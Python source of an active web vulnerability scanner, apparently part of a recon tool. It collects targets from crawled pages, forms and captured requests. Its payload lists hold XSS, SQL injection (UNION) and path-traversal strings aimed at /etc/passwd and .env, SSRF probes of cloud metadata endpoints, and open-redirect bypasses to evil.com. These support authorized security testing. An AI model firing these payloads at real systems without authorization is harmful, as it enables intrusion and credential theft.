"""
Active vulnerability scanner for WebRipper Recon 6.5.

Actually TESTS for vulnerabilities by sending payloads and analyzing responses.
This is what separates a recon tool from a real vulnerability scanner.

Tests: XSS (reflected), SQLi (error-based + boolean-blind), SSRF, LFI, Open Redirect.
Reports initial candidate findings (LIKELY / POSSIBLE); verification with proof is handled by the validator layer.
"""

from __future__ import annotations

import asyncio
import contextvars
import difflib
import html as html_module
import json
import re
import secrets
import time
import urllib.parse
from typing import Any, Dict, List, Optional, Set, Tuple
from urllib.parse import urljoin, urlparse, parse_qs, urlencode

import aiohttp

from ..localhost_resolver import lab_connector
from ..ledger import aiohttp_trace_configs

from .base import BaseScanner
from ..models import Finding, ScanResult, Severity


# ---------------------------------------------------------------------------
# Payloads — carefully crafted for detection, not damage
# ---------------------------------------------------------------------------

def assignment_lane_groups(groups, *, two_lanes, cf_lane=False):
    """Split assignment page groups across identity lanes.

    Wave 44 identity affinity: shared assignment/tracker state is
    keyed to the first identity that completes an assignment --
    that identity repeats fine, every later identity can 500 on a
    tracker unique constraint (live-proven).  The counterfactual
    experiment calibrates as the primary/owner identity before
    this phase, so path-template (per-user profile) groups are
    pinned to the primary lane -- or to the counterfactual
    owner lane when CF manufactured that identity -- instead of
    being split onto the secondary identity, where their proof
    would die on the poisoned tracker.  Other groups keep the
    two-lane split for wall time.
    """
    lanes = {"primary": [], "secondary": [], "counterfactual": []}
    template = [g for g in groups
                if any(t.get("path_template") for t in g)]
    template_ids = {id(g) for g in template}
    rest = [g for g in groups if id(g) not in template_ids]
    lanes["counterfactual" if cf_lane else "primary"].extend(template)
    # Balance: pinned template groups already load the primary
    # lane, so the alternating split starts on the secondary.
    offset = 1 if (template and two_lanes and not cf_lane) else 0
    for i, group in enumerate(rest):
        lane = "secondary" if two_lanes and (i + offset) % 2 \
            else "primary"
        lanes[lane].append(group)
    return lanes


# Per-family request attribution for phase-economy profiling.
# Concurrent targets share _requests_sent, so family cost is tracked
# via a contextvar set around each family call in _run_target.
_FAMILY_CTX: contextvars.ContextVar = contextvars.ContextVar(
    "wr_vuln_family", default="")

def _norm_body(body: str, *echoes: str) -> str:
    """Echo/volatile-normalized body for inert-surface detection.

    Assignment/feedback responses echo the submitted value and carry
    timestamps/counters, so byte-identity never fires even when the
    parameter is parameterized or ignored. Removing the submitted
    echoes (raw + URL-encoded) and volatile digit/hex runs makes
    'nothing perturbed' observable.
    """
    out = body or ""
    for echo in echoes:
        if echo:
            out = out.replace(echo, "")
            out = out.replace(urllib.parse.quote(echo, safe=""), "")
            out = out.replace(html_module.escape(echo), "")
    out = re.sub(r"[0-9a-fA-F]{16,}", "#", out)
    out = re.sub(r"\d{4,}", "#", out)
    return re.sub(r"\s+", " ", out).strip()


def _family_delta(scanner, before: Dict[str, int]) -> Dict[str, int]:
    now = getattr(scanner, "_family_requests", {}) or {}
    return {k: now[k] - before.get(k, 0) for k in sorted(now)
            if now[k] - before.get(k, 0)}


# XSS: unique canary that shouldn't appear naturally
_XSS_CANARY = "wrx7k9q"
_XSS_PAYLOADS = [
    f'<img src=x onerror={_XSS_CANARY}>',
    f'"><svg onload={_XSS_CANARY}>',
    f"'><script>{_XSS_CANARY}</script>",
    f"javascript:{_XSS_CANARY}//",
    f'{_XSS_CANARY}"onmouseover="',
]

# SQLi: payloads that trigger detectable errors or boolean/numeric deltas
_SQLI_ERROR_PAYLOADS = [
    ("'", "Single quote injection"),
    ("1'", "Numeric trailing quote injection"),
    ('"', "Double quote injection"),
    ("' OR '1'='1", "Boolean OR injection"),
    ('" OR "1"="1', "Double-quote boolean OR injection"),
    ("1 OR 1=1", "Numeric OR injection"),
    ("1' AND '1'='2", "Boolean AND false"),
    ("' UNION SELECT NULL--", "UNION injection"),
    ("' UNION SELECT NULL,NULL--", "UNION injection (2 columns)"),
    ("' UNION SELECT NULL,NULL,NULL--", "UNION injection (3 columns)"),
    # Parenthesized LIKE search shape: ((name LIKE '%q%' OR
    # description LIKE '%q%') AND deleted IS NULL). A plain
    # ' UNION is a syntax error inside the parens (near "UNION");
    # closing the pattern + parens first reaches the UNION parse
    # and its column-count oracle.
    ("')) UNION SELECT NULL--", "UNION injection (paren-close)"),
    ("') UNION SELECT NULL--", "UNION injection (single paren-close)"),
    ("')) UNION SELECT NULL,NULL--", "UNION injection (paren-close, 2 columns)"),
    ("1; SELECT 1--", "Stacked query probe"),
]

# SQL error signatures in responses (SQLite, MySQL, PostgreSQL, MSSQL, Oracle)
_JWT_IN_URL_RE = re.compile(
    r"\beyJ[A-Za-z0-9_-]{8,}\.[A-Za-z0-9_-]{2,}\.[A-Za-z0-9_-]*\b")
_SQLI_ERROR_PATTERNS = re.compile(
    r"(?:SQL syntax.*MySQL|You have an error in your SQL syntax"
    r"|check the manual that corresponds to your MySQL|mysql_fetch|Warning.*\Wmysqli?_"
    r"|valid MySQL result|MySqlClient\.|Unknown column\s+'|Operand should contain \d+ column"
    r"|PostgreSQL.*ERROR|pg_query|pg_exec|syntax error at or near"
    r"|invalid input syntax for (?:type )?(?:integer|numeric|bigint|smallint|double|real|uuid|boolean)"
    r"|operator does not exist:|unterminated quoted string at or near|Npgsql\."
    r"|Microsoft.*ODBC.*Driver|ODBC.*SQL Server"
    r"|ORA-\d{5}|Oracle.*Driver|PLS-\d{4}"
    r"|SQLite3?::|\[SQLITE_ERROR\]|SQLITE_ERROR:|unrecognized token"
    r"|sqlite3?\.(?:OperationalError|Warning|DatabaseError|ProgrammingError)"
    r"|near\s+[\"'].*?[\"']:\s*syntax error|no such column|incomplete input"
    r"|SQLSTATE\[\d{2}[A-Z0-9]{3}\]"
    r"|SQL Server.*\bError|unclosed quotation mark"
    r"|quoted string not properly terminated"
    r"|com\.mysql\.jdbc|org\.postgresql\.util\.PSQLException"
    # HSQLDB / H2 / Derby (embedded Java DBs): lesson and internal
    # apps surface these raw in JSON feedback fields.
    r"|org\.hsqldb\.|HSQLDB|malformed (?:binary )?string"
    r"|user lacks privilege or object not found"
    r"|unexpected token:?\s+\S+\s+in statement"
    r"|org\.h2\.jdbc|JdbcSQLSyntaxErrorException"
    r"|Table\s+\"[^\"]+\"\s+not found|Column\s+\"[^\"]+\"\s+not found"
    # UNION column-count oracle: the error a LIKE/search UNION probe
    # actually elicits when the column count is wrong.
    r"|same number of (?:result )?columns|different number of columns"
    r"|all SELECTs to have the same number|each UNION query must have"
    r"|combined using a UNION[^.]*same number of expressions|ORA-01789"
    r"|number of result columns|SELECT statements have a different number)",
    re.IGNORECASE,
)

# LFI: path traversal payloads (shallow through 6 levels deep).
# Classpath/resource-relative readers (Java getResourceAsStream and
# kin) cannot reach /etc/passwd but happily walk to sibling config:
# application.properties / WEB-INF/web.xml signatures prove the same
# traversal with a negative control in the validator.
_LFI_PAYLOADS = [
    ("../../etc/passwd", "root:x:0:0:"),
    ("../../../../../etc/passwd", "root:x:0:0:"),
    ("../../../../../../etc/passwd", "root:x:0:0:"),
    ("..\\..\\..\\..\\..\\windows\\win.ini", "[extensions]"),
    ("..\\..\\windows\\win.ini", "[extensions]"),
    ("....//....//....//....//etc/passwd", "root:x:0:0:"),
    ("/etc/passwd", "root:x:0:0:"),
    ("../application.properties", "server.port="),
    ("../../application.properties", "server.port="),
    ("../../../application.properties", "server.port="),
    ("../../../../application.properties", "server.port="),
    # Shallow webapp-relative traversal: an include rooted one
    # directory inside the webapp (e.g. /static/<value>) reaches
    # WEB-INF with a single ../ and is confined there -- deeper
    # payloads escape the webapp and fail, so depth-only lists
    # miss exactly this shape.
    ("../WEB-INF/web.xml", "<web-app"),
    ("WEB-INF/web.xml", "<web-app"),
    ("../../WEB-INF/web.xml", "<web-app"),
    ("../../../WEB-INF/web.xml", "<web-app"),
    ("../WEB-INF/classes/application.properties", "server.port="),
    ("../.env", "SECRET_KEY"),
    ("../../.env", "SECRET_KEY"),
]

# SSRF: internal address probes. file:// reaches local files on
# URL-fetchers that accept non-http schemes; the passwd signature
# is checked against baseline + invalid-URL controls.
_SSRF_PAYLOADS = [
    "file:///etc/passwd",
    "http://127.0.0.1:80",
    "http://localhost:80",
    "http://[::1]:80",
    "http://169.254.169.254/latest/meta-data/",  # AWS IMDS
    "http://169.254.169.254/metadata/instance?api-version=2021-02-01",  # Azure IMDS
    "http://metadata.google.internal/computeMetadata/v1/",  # GCP metadata
]

_IMDS_SIGNATURES = (
    # AWS IMDS
    "ami-id",
    "instance-id",
    "instance-type",
    "local-ipv4",
    "public-ipv4",
    "security-credentials",
    "iam/security-credentials",
    "iam/info",
    # Azure IMDS
    "azenvironment",
    "subscriptionid",
    "resourcegroupname",
    "vmid",
    # GCP metadata
    "service-accounts/default",
    "computemetadata",
    "numeric-project-id",
)

# Open Redirect: redirect to external domain. The bypass family
# covers filters that block absolute/scheme-relative forms but
# pass backslash-authority (browsers read "\\" as "/"),
# leading-space absolute URLs, and "@host" against servers that
# prefix their origin (userinfo flips the host). Slash-strip
# compensation: "///host" survives a server that strips one
# leading slash before reflecting, and "/@host" survives
# require-slash-then-strip-then-origin-prefix. Tab between
# slashes and a leading C0 control pass "//" blocklists because
# WHATWG parsing removes tab and strips leading C0. Scheme-colon
# forms leave the origin only cross-scheme, so both schemes are
# sent and proof is base-scheme aware. An origin + "/" prefix
# is never bypassed by this family: the slash terminates the
# authority and the rest is path, so it stays silent.
_REDIRECT_PAYLOADS = [
    "https://evil.com",
    "//evil.com",
    "/\\evil.com",
    "\\/evil.com",
    " https://evil.com",
    "@evil.com",
    "///evil.com",
    "/@evil.com",
    "/\t/evil.com",
    "\x01//evil.com",
    "https:evil.com",
    "http:evil.com",
]


# ---------------------------------------------------------------------------
# Parameter extraction from crawled data
# ---------------------------------------------------------------------------

def _inject_param(base_url: str, all_params: Dict[str, str],
                  target_param: str, payload: str) -> str:
    """Build a URL with one parameter replaced by payload, others preserved (safe against existing '?')."""
    parsed = urlparse(base_url)
    existing = {k: v[0] if v else "" for k, v in parse_qs(parsed.query, keep_blank_values=True).items()}
    params = dict(existing)
    params.update(all_params)
    params[target_param] = payload
    clean_base = f"{parsed.scheme}://{parsed.netloc}{parsed.path}" if parsed.scheme and parsed.netloc else base_url.split("?")[0]
    return f"{clean_base}?{urlencode(params)}"


# ---------------------------------------------------------------------------
# Scanner
# ---------------------------------------------------------------------------

class VulnScanner(BaseScanner):
    """Active vulnerability scanner — sends payloads, verifies exploitability."""

    @property
    def name(self) -> str:
        return "vulns"

    @property
    def description(self) -> str:
        return "Active vulnerability testing (XSS, SQLi, SSRF, LFI, Open Redirect, SSTI, CRLF, Command Injection)"

    def _target_cap(self, targets: List[Dict]) -> int:
        """Testing cap: observed inputs on a loopback lab get room.

        A template-driven app exposes ~150 endpoints whose params
        are all observed (JS templates/forms); the old 100 cap
        starved two thirds of them regardless of score. Remote
        targets keep the conservative cap (request economy).
        """
        n_catalog = sum(1 for t in targets if t.get("catalog"))
        host = (urlparse(getattr(self._settings, "url", "") or "")
                .hostname or "").lower()
        if host in ("127.0.0.1", "localhost", "::1") \
                or host.startswith("127."):
            n_observed = sum(1 for t in targets if not t.get("inferred"))
            return max(160, min(400, n_observed + 20, n_catalog + 400))
        return max(100, min(160, n_catalog + 20))

    def scan(self) -> ScanResult:
        start = time.time()
        self._requests_sent = 0
        self._stored_probes: List[Dict[str, Any]] = []
        authorized = bool(getattr(self._settings, "authorized", False))
        if not authorized:
            self._log("Active vulnerability scan running without explicit authorized=True flag.")

        # Collect all testable URLs with parameters
        targets = self._collect_targets()
        from ..perf_cache import filter_new_candidates_capped
        targets = filter_new_candidates_capped(
            self, targets,
            key=lambda t: (
                f"{t.get('method')}:{t.get('content_type')}:"
                f"{t.get('base_url')}|{t.get('param')}|"
                f"{sorted((t.get('all_params') or {}).items())}"),
            cap=self._target_cap(targets))
        if not targets and not (authorized
                                and self._has_catalog_surface()):
            self._log("No parameterized URLs found to test")
            return self._build_result(start, tested=0, authorized=authorized, requests_sent=0)

        self._log(f"Active vuln testing: {len(targets)} parameterized endpoints")

        try:
            self._run_coro_sync(self._run_tests(targets))
        except Exception as e:
            self._log(f"Vuln scanner error: {e}")

        likely = sum(1 for f in self._findings if f.confidence == "LIKELY")
        possible = sum(1 for f in self._findings if f.confidence == "POSSIBLE")
        self._log(f"Vuln scan complete: {likely} likely, {possible} possible, "
                  f"{len(self._findings)} total candidate findings")

        meta_out: Dict[str, Any] = {
            "tested": len(targets),
            "likely": likely,
            "possible": possible,
            "authorized": authorized,
            "requests_sent": self._requests_sent,
        }
        if self._stored_probes:
            meta_out["stored_probes"] = list(self._stored_probes)
        return self._build_result(start, **meta_out)

    def _collect_targets(self) -> List[Dict]:
        """Collect parameterized URLs and forms from crawled files, captured requests, and endpoint scanner."""
        targets: List[Dict] = []
        seen: Set[str] = set()

        def _is_valid_http_url(u: str) -> bool:
            if not u:
                return False
            p = urlparse(u)
            return p.scheme in ("http", "https") and bool(p.netloc)

        # Lab origins returned by an in-scope lab-start flow (exact
        # netlocs recorded by endpoint discovery) are in scope for
        # driving lab inputs; nothing else cross-origin is.
        lab_netlocs: Set[str] = set()
        if self._recon and hasattr(self._recon, "scan_results"):
            for _sr in self._recon.scan_results:
                for _f in _sr.findings:
                    _meta = _f.metadata if isinstance(
                        getattr(_f, "metadata", None), dict) else {}
                    if _meta.get("lab_origin"):
                        lab_netlocs.add(
                            urlparse(_meta["lab_origin"]).netloc.lower())
                    if _meta.get("via_lab_start") and _meta.get("full_url"):
                        lab_netlocs.add(
                            urlparse(_meta["full_url"]).netloc.lower())

        def _is_in_scope(u: str) -> bool:
            if not _is_valid_http_url(u):
                return False
            if urlparse(u).netloc.lower() in lab_netlocs:
                return True
            if getattr(self._settings, "include_external", False):
                return True
            target_url = self._get_target_url() or ""
            allowed = [target_url] + list(getattr(self._settings, "multi_targets", []) or [])
            allowed = [a for a in allowed if a]
            if not allowed:
                return True
            p = urlparse(u)
            same_origin = bool(getattr(self._settings, "same_origin_only", True))
            req_netloc = p.netloc.lower()
            req_host = (p.hostname or "").lower()
            for base in allowed:
                bp = urlparse(base)
                if not bp.netloc:
                    continue
                if same_origin:
                    if req_netloc == bp.netloc.lower():
                        # Base-path containment: never fuzz sibling
                        # mounts at the origin root.
                        from ..scope_path import (
                            path_in_scope, scope_prefixes)
                        prefixes = scope_prefixes(self._settings)
                        if prefixes:
                            return path_in_scope(p.path or "/", prefixes)
                        return True
                else:
                    bh = (bp.hostname or "").lower()
                    if bh and (req_host == bh or req_host.endswith("." + bh)):
                        return True
            return False

        inferred_targets: List[Dict] = []
        inferred_by_key: Dict[str, Dict] = {}
        by_key: Dict[str, Dict] = {}

        def _add_target(base_url: str, param: str, original: str, all_params: Dict[str, str],
                        source: str, method: str = "GET", content_type: str = "query",
                        inferred: bool = False, csrf_header: str = "",
                        page_url: str = "", catalog: bool = False,
                        path_template: bool = False,
                        xml_elements=None) -> None:
            if not _is_valid_http_url(base_url) or not param:
                return
            # Never fuzz session-ending / destructive actions:
            # probing /logout/?next= kills the operator session for
            # every later seeded target and lab-start flow.
            if re.search(
                    r"(?:^|/)(?:logout|signout|sign-out|log-out|stop|"
                    r"delete|destroy|remove|terminate|shutdown)"
                    r"(?:[/_\-.]|$)",
                    urlparse(base_url).path or "", re.IGNORECASE):
                return
            # Shape dedup: /rest/products/search and .../search/ are
            # one test surface, not two capped slots.
            norm_base = base_url.rstrip("/") or base_url
            key = f"{method.upper()}:{content_type}:{norm_base}|{param}"
            if key in seen:
                # Same surface seen again with richer provenance
                # (catalog form + its page): merge, don't drop it.
                existing = by_key.get(key)
                if existing is not None:
                    if catalog and not existing.get("catalog"):
                        existing["catalog"] = True
                    if page_url and not existing.get("page_url"):
                        existing["page_url"] = page_url
                # Upgrade an earlier inferred candidate when an explicit observation arrives
                if not inferred and key in inferred_by_key:
                    old_entry = inferred_by_key.pop(key)
                    if old_entry in inferred_targets:
                        inferred_targets.remove(old_entry)
                    targets.append({
                        "base_url": base_url,
                        "param": param,
                        "original": original,
                        "all_params": dict(all_params),
                        "source": source,
                        "method": method.upper(),
                        "content_type": content_type,
                        "inferred": False,
                        "csrf_header": csrf_header,
                        "page_url": page_url,
                        "catalog": catalog,
                        "path_template": path_template,
                        "xml_elements": list(xml_elements or []),
                    })
                return
            seen.add(key)
            entry = {
                "base_url": base_url,
                "param": param,
                "original": original,
                "all_params": dict(all_params),
                "source": source,
                "method": method.upper(),
                "content_type": content_type,
                "inferred": bool(inferred),
                "csrf_header": csrf_header,
                "page_url": page_url,
                "catalog": catalog,
                "path_template": path_template,
                "xml_elements": list(xml_elements or []),
            }
            by_key[key] = entry
            if inferred:
                inferred_targets.append(entry)
                inferred_by_key[key] = entry
            else:
                targets.append(entry)

        files = getattr(self._report, "files", None) or getattr(self._report, "downloaded_files", None) or []

        # From crawled pages with query parameters
        for f in files:
            u = getattr(f, "url", "")
            err = getattr(f, "error", "")
            if not u or err or not _is_in_scope(u):
                continue
            parsed = urlparse(u)
            if not parsed.query:
                continue
            params = parse_qs(parsed.query, keep_blank_values=True)
            base = f"{parsed.scheme}://{parsed.netloc}{parsed.path}"
            all_p = {k: v[0] if v else "" for k, v in params.items()}
            for param_name in params:
                _add_target(base, param_name, all_p[param_name], all_p, "crawled")

        # From HTML forms (GET and POST, with or without explicit action)
        _html_exts = (".html", ".htm", ".php", ".asp", ".aspx", ".jsp", ".xhtml")
        for f in files:
            u = getattr(f, "url", "")
            err = getattr(f, "error", "")
            local_path = getattr(f, "local_path", "")
            if not u or err or not _is_valid_http_url(u) or not local_path:
                continue
            ct = (getattr(f, "content_type", "") or "").lower()
            url_path = urlparse(u).path.lower()
            is_html_file = (
                local_path.lower().endswith(_html_exts)
                or url_path.endswith(_html_exts)
                or "text/html" in ct
                or "application/xhtml" in ct
            )
            if not is_html_file:
                continue
            try:
                with open(local_path, "r", encoding="utf-8", errors="ignore") as fh:
                    content = fh.read(500_000)
                if "<form" not in content.lower():
                    continue
                from bs4 import BeautifulSoup
                soup = BeautifulSoup(content, "html.parser")
                for form_tag in soup.find_all("form"):
                    action = str(form_tag.get("action") or "").strip()
                    full_action = urljoin(u, action) if action else u
                    if not _is_in_scope(full_action):
                        continue

                    method = str(form_tag.get("method") or "GET").upper()
                    if method not in ("GET", "POST"):
                        continue

                    p_act = urlparse(full_action)
                    clean_action = f"{p_act.scheme}://{p_act.netloc}{p_act.path}"
                    act_params = {
                        k: v[0] if v else ""
                        for k, v in parse_qs(p_act.query, keep_blank_values=True).items()
                    }
                    all_p = dict(act_params)
                    testable_fields: List[str] = []

                    for inp in form_tag.find_all(["input", "textarea", "select"]):
                        fname = str(inp.get("name") or "").strip()
                        if not fname:
                            continue
                        if inp.name == "input":
                            itype = str(inp.get("type") or "text").lower()
                            if itype in ("submit", "button", "reset", "image", "file"):
                                continue
                            fval = str(inp.get("value") or "")
                            all_p.setdefault(fname, fval)
                            is_csrf_field = itype == "hidden" and any(
                                ck in fname.lower()
                                for ck in ("csrf", "xsrf", "__requestverificationtoken", "authenticity_token")
                            )
                            if not is_csrf_field and fname not in testable_fields:
                                testable_fields.append(fname)
                        elif inp.name == "textarea":
                            all_p.setdefault(fname, inp.get_text() or "")
                            if fname not in testable_fields:
                                testable_fields.append(fname)
                        elif inp.name == "select":
                            opt_val = ""
                            sel_opt = inp.find("option", selected=True) or inp.find("option")
                            if sel_opt is not None:
                                raw_ov = sel_opt.get("value")
                                opt_val = str(raw_ov if raw_ov is not None else (sel_opt.get_text() or ""))
                            all_p.setdefault(fname, opt_val)
                            if fname not in testable_fields:
                                testable_fields.append(fname)

                    if not testable_fields:
                        continue

                    ctype = "form" if method == "POST" else "query"
                    for inp in testable_fields:
                        _add_target(clean_action, inp, all_p.get(inp, ""), all_p, "form", method=method, content_type=ctype)
            except (OSError, IOError):
                continue

        # From captured network requests (XHR / Fetch / API calls observed at runtime)
        captured = getattr(self._report, "captured_requests", None) or []
        for req in captured:
            if isinstance(req, dict):
                u = req.get("url", "")
                method = str(req.get("method", "GET") or "GET").upper()
                body_raw = req.get("post_data") or req.get("body")
            elif hasattr(req, "url"):
                u = getattr(req, "url", "")
                method = str(getattr(req, "method", "GET") or "GET").upper()
                body_raw = getattr(req, "post_data", None) or getattr(req, "body", None)
            else:
                continue

            if not _is_in_scope(u):
                continue
            parsed = urlparse(u)
            base = f"{parsed.scheme}://{parsed.netloc}{parsed.path}"

            if parsed.query:
                params = parse_qs(parsed.query, keep_blank_values=True)
                all_p = {k: v[0] if v else "" for k, v in params.items()}
                for param_name in params:
                    _add_target(base, param_name, all_p[param_name], all_p, "network_capture")

            if method == "POST" and body_raw:
                body_dict: Optional[Dict[str, str]] = None
                ctype = "form"
                if isinstance(body_raw, dict):
                    body_dict = {str(k): str(v) for k, v in body_raw.items() if isinstance(v, (str, int, float, bool))}
                    ctype = "json"
                elif isinstance(body_raw, str):
                    stripped = body_raw.strip()
                    if stripped.startswith("{"):
                        try:
                            parsed_json = json.loads(stripped)
                            if isinstance(parsed_json, dict):
                                body_dict = {str(k): str(v) for k, v in parsed_json.items() if isinstance(v, (str, int, float, bool))}
                                ctype = "json"
                        except Exception:
                            body_dict = None
                    if body_dict is None and "=" in stripped:
                        qs = parse_qs(stripped, keep_blank_values=True)
                        if qs:
                            body_dict = {k: v[0] if v else "" for k, v in qs.items()}
                            ctype = "form"
                if body_dict:
                    for param_name, orig_val in body_dict.items():
                        _add_target(base, param_name, orig_val, body_dict, "network_capture", method="POST", content_type=ctype)

        # From recon findings (EndpointScanner and PathScanner)
        if self._recon and hasattr(self._recon, 'scan_results'):
            _all_findings = [f for sr in self._recon.scan_results
                             for f in sr.findings]
            # Authenticated catalog forms are the real attack surface;
            # they must not be crowded out of the target cap by
            # inferred/garbage endpoints discovered earlier.
            _all_findings.sort(
                key=lambda f: -int((f.metadata or {}).get(
                    "discovery_priority", 0) or 0)
                if isinstance(getattr(f, "metadata", None), dict) else 0)
            for f in _all_findings:
                if True:
                    if f.category not in ("endpoints", "paths"):
                        continue
                    meta = f.metadata if isinstance(getattr(f, "metadata", None), dict) else {}
                    if meta.get("type") == "graphql_operation":
                        continue
                    cand = f.url or meta.get("full_url", "") or (f.title if f.title.startswith(("http://", "https://", "/")) else "")
                    if not cand or "${" in cand:
                        continue
                    if cand.startswith("/") and _is_valid_http_url(self._settings.url):
                        cand = urljoin(self._settings.url, cand)
                    if not _is_in_scope(cand):
                        continue
                    from .discovery import is_destructive_path
                    if is_destructive_path(cand):
                        continue
                    parsed = urlparse(cand)
                    if ("{" in parsed.path or "}" in parsed.path) \
                            and not meta.get("catalog_form"):
                        continue
                    full_base = f"{parsed.scheme}://{parsed.netloc}{parsed.path}"
                    source_tag = "endpoints_scanner" if f.category == "endpoints" else "paths_scanner"
                    raw_method = str(meta.get("method", "GET") or "GET").upper()
                    req_method = "POST" if raw_method == "POST" else "GET"
                    # Discovered body encoding (OpenAPI requestBody / JS
                    # JSON.stringify) decides replay format: a JSON login
                    # probed as form data never reaches the handler.
                    meta_ctype = str(meta.get("content_type", "") or "").lower()
                    if req_method == "POST" and meta_ctype in ("json", "form", "xml"):
                        req_ctype = meta_ctype
                    else:
                        req_ctype = "form" if req_method == "POST" else "query"

                    if parsed.query:
                        params = parse_qs(parsed.query, keep_blank_values=True)
                        all_p = {k: v[0] if v else "" for k, v in params.items()}
                        for param_name in params:
                            _add_target(full_base, param_name, all_p[param_name], all_p, source_tag)

                    # Wire discovered HTML forms (exact action, method, fields, defaults)
                    for frm in (meta.get("forms") or []):
                        if not isinstance(frm, dict):
                            continue
                        f_action = str(frm.get("action", "") or full_base).strip()
                        if f_action.startswith("/") and _is_valid_http_url(self._settings.url):
                            f_action = urljoin(self._settings.url, f_action)
                        if not _is_in_scope(f_action):
                            continue
                        p_fa = urlparse(f_action)
                        fa_base = f"{p_fa.scheme}://{p_fa.netloc}{p_fa.path}"
                        fa_method = str(frm.get("method", "GET") or "GET").upper()
                        if fa_method not in ("GET", "POST"):
                            fa_method = "POST" if fa_method in ("PUT", "PATCH") else "GET"
                        fa_ctype = "form" if fa_method == "POST" else "query"
                        fa_params = {
                            k: v[0] if v else ""
                            for k, v in parse_qs(p_fa.query, keep_blank_values=True).items()
                        }
                        testable_fields: List[str] = []
                        for fld in (frm.get("fields") or []):
                            if not isinstance(fld, dict):
                                continue
                            fname = str(fld.get("name", "") or "").strip()
                            if not fname:
                                continue
                            ftype = str(fld.get("type", "text") or "text").lower()
                            if ftype in ("submit", "button", "reset", "image", "file"):
                                continue
                            fa_params.setdefault(fname, str(fld.get("value") or ""))
                            is_csrf = ftype == "hidden" and any(
                                ck in fname.lower()
                                for ck in ("csrf", "xsrf", "__requestverificationtoken", "authenticity_token")
                            )
                            if not is_csrf and fname not in testable_fields:
                                testable_fields.append(fname)
                        for fname in testable_fields:
                            _add_target(
                                fa_base,
                                fname,
                                fa_params.get(fname, ""),
                                fa_params,
                                f"{source_tag}_form",
                                method=fa_method,
                                content_type=fa_ctype,
                                csrf_header=str(
                                    meta.get("csrf_header", "") or ""),
                                page_url=str(meta.get("page_url", "") or ""),
                                catalog=bool(meta.get("catalog_form")),
                            )

                    # Catalog path-template form (/profile/{userId}):
                    # the template variable is the testable parameter.
                    if meta.get("catalog_form") and "{" in parsed.path:
                        for var in re.findall(r"\{([^}/]+)\}", parsed.path):
                            _add_target(
                                full_base, var, "", {},
                                f"{source_tag}_form",
                                method=req_method,
                                content_type="query",
                                page_url=str(meta.get("page_url", "") or ""),
                                catalog=True, path_template=True)

                    # Wire discovered link query parameters
                    for lp in (meta.get("link_params") or []):
                        if not isinstance(lp, dict):
                            continue
                        lp_url = str(lp.get("url", "") or "").strip()
                        if lp_url.startswith("/") and _is_valid_http_url(self._settings.url):
                            lp_url = urljoin(self._settings.url, lp_url)
                        if not _is_in_scope(lp_url):
                            continue
                        p_lp = urlparse(lp_url)
                        lp_base = f"{p_lp.scheme}://{p_lp.netloc}{p_lp.path}"
                        lp_map = lp.get("params") if isinstance(lp.get("params"), dict) else {}
                        if not lp_map and p_lp.query:
                            lp_map = {k: v[0] if v else "" for k, v in parse_qs(p_lp.query, keep_blank_values=True).items()}
                        for qname, qval in lp_map.items():
                            if qname:
                                _add_target(
                                    lp_base,
                                    str(qname),
                                    str(qval or ""),
                                    {str(k): str(v or "") for k, v in lp_map.items() if k},
                                    f"{source_tag}_link",
                                )

                    # Wire metadata params (observed + inferred) from BOTH endpoints and paths
                    inferred_set = {
                        str(ip) for ip in (meta.get("inferred_params") or []) if isinstance(ip, str) and ip.strip()
                    }
                    meta_params = meta.get("params") or []
                    param_sources = meta.get("param_sources") if isinstance(
                        meta.get("param_sources"), dict) else {}
                    if isinstance(meta_params, list) and meta_params:
                        # Response JSON keys are not inputs: skip params whose
                        # only source is a JSON response body.
                        clean_names = [
                            p for p in meta_params
                            if isinstance(p, str) and p.strip()
                            and param_sources.get(p, "") != "json_response"
                        ]
                        param_values = meta.get("param_values") or {}
                        if not isinstance(param_values, dict):
                            param_values = {}
                        all_p = {p: str(param_values.get(p, "test"))
                                 for p in clean_names}
                        for param_name in clean_names:
                            is_inf = param_name in inferred_set
                            _add_target(
                                full_base,
                                param_name,
                                all_p[param_name],
                                all_p,
                                "inferred" if is_inf else source_tag,
                                method=req_method,
                                content_type=req_ctype,
                                inferred=is_inf,
                                csrf_header=str(
                                    meta.get("csrf_header", "") or ""),
                                page_url=str(meta.get("page_url", "") or ""),
                                catalog=bool(meta.get("catalog_form")),
                                xml_elements=meta.get("xml_elements")
                                or None,
                            )
                    elif inferred_set:
                        all_p = {p: "test" for p in sorted(inferred_set)}
                        for param_name in sorted(inferred_set):
                            _add_target(
                                full_base,
                                param_name,
                                "test",
                                all_p,
                                "inferred",
                                method="GET",
                                content_type="query",
                                inferred=True,
                            )

                    # Response JSON keys (total, coupon_reused_ok, ...) are
                    # output fields, not inputs: never fuzz them unless the
                    # same name was also observed as a request/form/link
                    # parameter, in which case it is already wired above.

        combined = targets + inferred_targets
        # Request economy: the 100-target cap must be spent on
        # high-value surfaces (API search/collections, observed
        # inputs) before inferred SPA-route params that cold bundle
        # discovery floods the list with.
        from .discovery import endpoint_value_score

        def _target_score(t: Dict) -> float:
            meta = {"params": [t.get("param", "")],
                    "param_sources": {t.get("param", ""): t.get("source", "")}}
            score = endpoint_value_score(
                f"{t.get('base_url', '')}?{t.get('param', '')}=", meta)
            if t.get("inferred"):
                score -= 25
            # A target carrying dozens of inferred params is bundle
            # noise (every identifier in a JS chunk), not a real form:
            # deprioritize so the cap reaches genuine inputs first.
            n_params = len(t.get("all_params") or {})
            if n_params > 20:
                score -= 60
            elif n_params > 10:
                score -= 20
            if str(t.get("method", "GET")).upper() == "POST":
                score += 5
            if t.get("catalog"):
                # Authenticated catalog/assignment forms are observed
                # attack surface; provenance must survive re-scoring
                # or inferred endpoints crowd them out of the cap.
                score += 30
                # Within catalog forms, spend the cap on injectable /
                # tamperable fields, not answer/flag/quantity filler.
                param = str(t.get("param", "")).lower()
                if re.search(r"field|query|user|total|price|amount|"
                             r"url|name|search|input|text|comment|"
                             r"review|message|email|id", param):
                    score += 12
                if re.search(r"^(qty|quantity|stars|rating|checkbox|"
                             r"radio|select|agree|remember|success|"
                             r"answer|flag|hidden|validate|error|"
                             r"network|magic|change)", param):
                    score -= 18
                if t.get("path_template"):
                    score += 15
            return score

        combined.sort(key=_target_score, reverse=True)
        # Per-endpoint cap: one error page reflecting every query
        # param otherwise yields dozens of near-duplicate candidates
        # (and validator probes). Keep the best-scored few params
        # per endpoint; coverage of other endpoints wins.
        per_endpoint: Dict[str, int] = {}
        capped: List[Dict] = []
        for t in combined:
            key = f"{t.get('method', 'GET')}:{t.get('base_url', '')}"
            # Catalog assignment forms carry many fields (qty/field
            # grids); the injectable one is often past slot 3.
